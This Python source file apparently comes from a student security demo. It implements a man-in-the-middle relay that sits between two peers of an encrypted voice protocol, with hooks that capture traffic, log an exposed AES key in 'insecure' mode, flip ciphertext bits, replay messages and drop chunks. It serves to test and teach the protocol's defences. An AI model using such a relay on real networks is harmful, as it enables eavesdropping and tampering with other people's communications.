"""Transparent (byte/message-level) MITM relay.

The real Sender is told to connect to *this* laptop's IP instead of the
real Receiver's; this relay then opens its own outgoing connection to the
real Receiver and shuttles messages between the two sockets. It never
touches the cryptography -- which is exactly how a network-layer attacker
(a rogue Wi-Fi AP, ARP spoofing, a compromised router) behaves in real
life: it sees framed JSON messages going past, not plaintext audio.

Three attack hooks are provided, each toggled independently so the demo
can show one at a time, and each is logged with WARNING/INFO so the log
file becomes the evidence for the "Results" section of the paper:

  capture_passive   -- never modifies anything; just writes every CHUNK's
                        raw fields to captures/*.jsonl for offline analysis
                        by attacks/passive.py (entropy, ECB pattern leak,
                        and -- insecure mode only -- reading the AES key
                        straight out of the KEYX message).
  tamper_every_nth   -- flips one bit inside the ciphertext of every Nth
                        CHUNK before forwarding it (active attack: data
                        corruption / integrity attack).
  replay_last_message-- after a complete message (END) has passed through,
                        waits `replay_delay` seconds and re-sends every
                        chunk of that same message again, unchanged,
                        down the same direction (active attack: replay).
  drop_every_nth      -- silently discards (never forwards) every Nth CHUNK
                        instead of sending it on (active attack: denial of
                        service). Unlike tamper_every_nth this is not an
                        integrity attack: the chunk is simply never
                        delivered, so there is nothing for the HMAC to
                        reject -- it demonstrates that confidentiality and
                        integrity mechanisms do not, by themselves, protect
                        *availability* (Stallings' 4th classical active
                        attack category, alongside masquerade/replay/
                        modification, which the other three hooks already
                        cover).
"""
import json
import os
import socket
import threading
import time

from securevoice.config import CAPTURE_DIR
from securevoice.net.framing import send_msg, recv_msg, b64d, b64e


class TransparentRelay:
    def __init__(self, listen_port: int, upstream_host: str, upstream_port: int, on_event=print):
        self.listen_port = listen_port
        self.upstream_host = upstream_host
        self.upstream_port = upstream_port
        self.on_event = on_event

        self.capture_passive = False
        self.tamper_every_nth = 0          # 0 = off; e.g. 5 = flip a bit in every 5th chunk
        self.replay_last_message = False
        self.replay_delay = 3.0
        self.drop_every_nth = 0            # 0 = off; e.g. 4 = silently drop every 4th chunk (DoS)

        self.connected = False             # both real peers linked through this relay
        self.chunks_relayed = 0
        self.tampered_count = 0
        self.replayed_count = 0
        self.dropped_count = 0

        self._capture_path = os.path.join(CAPTURE_DIR, f"relay_capture_{time.strftime('%Y%m%d_%H%M%S')}.jsonl")
        self._capture_file = None
        self._stop = threading.Event()
        self._chunk_counts = {"a2b": 0, "b2a": 0}
        self._message_buffers = {"a2b": [], "b2a": []}
        self._client_sock: socket.socket | None = None
        self._upstream_sock: socket.socket | None = None

    def run_forever(self) -> None:
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind(("0.0.0.0", self.listen_port))
        srv.listen(1)
        self.on_event("INFO", f"MITM listening on 0.0.0.0:{self.listen_port}, "
                               f"will relay to real peer at {self.upstream_host}:{self.upstream_port}")
        client, addr = srv.accept()
        self.on_event("INFO", f"Sender/client connected from {addr[0]}:{addr[1]}")
        self._client_sock = client

        upstream = socket.create_connection((self.upstream_host, self.upstream_port), timeout=10)
        self.on_event("INFO", f"connected onward to real peer at {self.upstream_host}:{self.upstream_port}")
        self._upstream_sock = upstream
        self.connected = True

        if self.capture_passive:
            self._capture_file = open(self._capture_path, "a", encoding="utf-8")
            self.on_event("INFO", f"passive capture -> {self._capture_path}")

        t1 = threading.Thread(target=self._pump, args=(client, upstream, "a2b"), daemon=True)
        t2 = threading.Thread(target=self._pump, args=(upstream, client, "b2a"), daemon=True)
        t1.start(); t2.start()
        t1.join(); t2.join()
        if self._capture_file:
            self._capture_file.close()

    def stop(self) -> None:
        self._stop.set()
        for s in (self._client_sock, self._upstream_sock):
            if s is not None:
                try:
                    s.close()
                except OSError:
                    pass

    def _pump(self, src: socket.socket, dst: socket.socket, direction: str) -> None:
        while not self._stop.is_set():
            try:
                msg = recv_msg(src)
            except (ConnectionError, OSError):
                self.on_event("INFO", f"[{direction}] connection closed")
                return

            if self.capture_passive:
                self._log_capture(direction, msg)
                if msg["type"] == "KEYX" and msg.get("mode") == "insecure":
                    self.on_event("WARNING", f"[{direction}] PASSIVE CAPTURE: insecure KEYX exposes "
                                              f"aes_key in the clear -> {msg['aes_key'][:24]}...")

            if msg["type"] == "CHUNK":
                self._chunk_counts[direction] += 1
                self.chunks_relayed += 1
                self._message_buffers[direction].append(msg)
                if self.drop_every_nth and self._chunk_counts[direction] % self.drop_every_nth == 0:
                    self.dropped_count += 1
                    self.on_event("WARNING", f"[{direction}] ACTIVE ATTACK (DoS): silently dropped seq="
                                              f"{msg.get('seq')} -- chunk never reaches the real peer, and "
                                              f"there is no ciphertext for an HMAC check to reject, since "
                                              f"nothing was delivered at all")
                    continue
                if self.tamper_every_nth and self._chunk_counts[direction] % self.tamper_every_nth == 0:
                    msg = self._tamper(msg, direction)
                    self.tampered_count += 1

            if msg["type"] == "END" and self.replay_last_message and self._message_buffers[direction]:
                buffered = list(self._message_buffers[direction])
                self._message_buffers[direction] = []
                threading.Thread(target=self._replay_later, args=(dst, direction, buffered), daemon=True).start()
            elif msg["type"] == "END":
                self._message_buffers[direction] = []

            try:
                send_msg(dst, msg)
            except (ConnectionError, OSError):
                self.on_event("INFO", f"[{direction}] forward failed, peer gone")
                return

    def _tamper(self, msg: dict, direction: str) -> dict:
        ct = bytearray(b64d(msg["ct"]))
        ct[0] ^= 0x01
        msg = dict(msg)
        msg["ct"] = b64e(bytes(ct))
        self.on_event("WARNING", f"[{direction}] ACTIVE ATTACK: flipped one bit of seq={msg.get('seq')} ciphertext before forwarding")
        return msg

    def _replay_later(self, dst: socket.socket, direction: str, buffered_chunks: list) -> None:
        time.sleep(self.replay_delay)
        self.on_event("WARNING", f"[{direction}] ACTIVE ATTACK: replaying {len(buffered_chunks)} old chunks "
                                  f"from the previous message")
        try:
            for msg in buffered_chunks:
                send_msg(dst, msg)
            send_msg(dst, {"type": "END"})
            self.replayed_count += 1
        except (ConnectionError, OSError):
            self.on_event("INFO", f"[{direction}] replay failed, peer gone")

    def _log_capture(self, direction: str, msg: dict) -> None:
        record = {"t": time.time(), "dir": direction, **msg}
        self._capture_file.write(json.dumps(record) + "\n")
        self._capture_file.flush()
